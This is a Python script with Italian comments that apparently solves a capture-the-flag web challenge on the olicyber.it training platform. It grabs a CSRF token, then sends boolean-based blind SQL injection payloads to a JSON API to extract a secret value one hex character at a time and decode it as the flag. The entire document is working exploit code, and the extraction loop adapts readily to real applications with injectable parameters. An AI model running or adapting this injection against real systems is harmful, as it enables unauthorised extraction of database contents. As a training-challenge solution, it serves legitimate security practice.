import requests
import re

class Inj:
    def __init__(self, base_url):
        self.base_url = base_url.rstrip('/')
        self.session = requests.Session()
        # Ottiene il token CSRF dalla pagina
        r = self.session.get(f"{self.base_url}/blind")
        match = re.search(r"csrf_token\s=\s'([^']+)'", r.text)
        if not match:
            raise ValueError(f"Impossibile trovare il token CSRF su {self.base_url}/blind")
        self.csrf_token = match.group(1)
        self.headers = {"X-CSRFToken": self.csrf_token}

    def blind(self, query):
        url = f"{self.base_url}/api/blind"
        payload = {"query": query}
        r = self.session.post(url, json=payload, headers=self.headers)
        data = r.json()
        return data.get("result"), data.get("sql_error")

def main():
    inj = Inj('http://web-17.challs.olicyber.it')

    dictionary = '0123456789abcdef'
    result = ''

    print("Inizio estrazione della flag tramite Blind SQL Injection...")

    while True:
        for c in dictionary:
            question = f"1' and (select 1 from secret where HEX(asecret) LIKE '{result+c}%')='1"
            response, error = inj.blind(question)
            if response == 'Success':
                result += c
                # Mostra il progresso decodificando i byte completi trovati finora
                current_text = ""
                if len(result) % 2 == 0:
                    current_text = bytes.fromhex(result).decode(errors='ignore')
                print(f"[+] Carattere trovato: '{c}' | Hex: {result} | Testo: {current_text}")
                break
        else:
            # Se nessun carattere del dizionario ha avuto successo, la stringa è terminata
            break

    print("\nEstrazione completata!")
    print(f"Valore HEX finale: {result}")
    try:
        flag = bytes.fromhex(result).decode('utf-8')
        print(f"FLAG: {flag}")
    except Exception as e:
        print(f"Errore nella decodifica: {e}")

if __name__ == "__main__":
    main()